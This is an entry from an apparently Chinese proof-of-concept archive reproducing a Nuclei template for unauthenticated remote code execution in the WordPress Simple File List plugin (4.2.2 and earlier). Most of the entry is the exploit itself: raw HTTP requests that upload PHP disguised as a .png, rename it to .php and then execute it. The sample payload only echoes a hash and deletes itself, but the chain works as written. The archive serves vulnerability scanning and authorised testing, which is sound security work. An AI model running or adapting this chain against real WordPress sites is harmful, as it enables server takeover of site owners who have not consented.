---
title: 'simple-file-list-rce: WordPress Simple File List <=4.2.2 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Simple File List
published: '2026-08-18'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/simple-file-list-rce.yaml
biupoc_url: https://poc.biu.life/ti/SJcZ_SEOXiGY9e1efb_F54E45rXwpNPTcx_P3OtsAybgLuzuYapl5wa3yjEIFiRLDvTxgMpjICffdI746Z8ZrcPTlUzjKQsOLVuhwJXyNBHGQSWciOELg2INV_5WQrkM-Q
references: []
---

# simple-file-list-rce: WordPress Simple File List <=4.2.2 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/SJcZ_SEOXiGY9e1efb_F54E45rXwpNPTcx_P3OtsAybgLuzuYapl5wa3yjEIFiRLDvTxgMpjICffdI746Z8ZrcPTlUzjKQsOLVuhwJXyNBHGQSWciOELg2INV_5WQrkM-Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Simple File List
- **收录日期**：2026-08-18
- **PoC 状态**：Public

## 描述

An unrestricted file upload vulnerability in the WordPress Simple File List plugin before version 4.2.3 allows unauthenticated remote attackers to achieve remote code execution. The plugin's upload endpoint (ee-upload-engine.php) restricts file uploads based on extension, but lacks proper validation after file renaming. An attacker can first upload a PHP payload disguised as a .png file, then use the plugin’s ee-file-engine.php rename functionality to change the extension to .php. This bypasses upload restrictions and results in the uploaded payload being executable on the server.

## PoC

```yaml
id: simple-file-list-rce

info:
  name: WordPress Simple File List <=4.2.2 - Remote Code Execution
  author: princechaddha
  severity: critical
  description: |
    An unrestricted file upload vulnerability in the WordPress Simple File List plugin before version 4.2.3 allows unauthenticated remote attackers to achieve remote code execution. The plugin's upload endpoint (ee-upload-engine.php) restricts file uploads based on extension, but lacks proper validation after file renaming. An attacker can first upload a PHP payload disguised as a .png file, then use the plugin’s ee-file-engine.php rename functionality to change the extension to .php. This bypasses upload restrictions and results in the uploaded payload being executable on the server.
  impact: |
    Unauthenticated attackers can upload and execute PHP files by first uploading as .png then renaming to .php, achieving remote code execution on the WordPress server.
  remediation: |
    Upgrade WordPress Simple File List plugin to version 4.2.3 or later that properly validates file extensions during rename operations.
  reference:
    - https://wpscan.com/vulnerability/10192
    - https://github.com/advisories/GHSA-8xp7-p66p-4h9h
    - https://nvd.nist.gov/vuln/detail/CVE-2025-34085
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cwe-id: CWE-434
  metadata:
    verified: true
    max-request: 3
    fofa-query: body="/wp-content/plugins/simple-file-list/"
  tags: wordpress,wp-plugin,wp,rce,file-upload,intrusive,simple-file-list,vuln

variables:
  filepath: '{{rand_base(7, "abcdefghi")}}'
  string: "wordpress-rce-simplefilelist"

http:
  - raw:
      - |
        POST /wp-content/plugins/simple-file-list/ee-upload-engine.php HTTP/1.1
        Host: {{Hostname}}
        Accept: */*
        Content-Type: multipart/form-data; boundary=6985fa39c0698d07f6d418b37388e1b2

        --6985fa39c0698d07f6d418b37388e1b2
        Content-Disposition: form-data; name="eeSFL_ID"

        1
        --6985fa39c0698d07f6d418b37388e1b2
        Content-Disposition: form-data; name="eeSFL_FileUploadDir"

        /wp-content/uploads/simple-file-list/
        --6985fa39c0698d07f6d418b37388e1b2
        Content-Disposition: form-data; name="eeSFL_Timestamp"

        1587258885
        --6985fa39c0698d07f6d418b37388e1b2
        Content-Disposition: form-data; name="eeSFL_Token"

        ba288252629a5399759b6fde1e205bc2
        --6985fa39c0698d07f6d418b37388e1b2
        Content-Disposition: form-data; name="file"; filename="{{filepath}}.png"
        Content-Type: image/png

        <?php echo md5("{{string}}");unlink(__FILE__);?>
        --6985fa39c0698d07f6d418b37388e1b2--

      - |
        POST /wp-content/plugins/simple-file-list/ee-file-engine.php HTTP/1.1
        Host: {{Hostname}}
        X-Requested-With: XMLHttpRequest
        Accept: */*
        Content-Type: application/x-www-form-urlencoded

        eeSFL_ID=1&eeFileOld={{filepath}}.png&eeListFolder=%2F&eeFileAction=Rename%7C{{filepath}}.php

      - |
        GET /wp-content/uploads/simple-file-list/{{filepath}}.php HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body_3
        words:
          - '{{md5(string)}}'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022068a54e5bd14d59087893087cabc484fd6b2c1493e5aabe3156a16e2c03c43f6802210095b7cdb91d03ffcd4cb2459b6f7b153cab0a952f75f6cdfe8b859d78351e235e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_simple-file-list-rce-wordpress-simple-file-list-4-2-2-remote-code-execution.yaml`](../../pocs/2026/2026_simple-file-list-rce-wordpress-simple-file-list-4-2-2-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/simple-file-list-rce.yaml
- 无
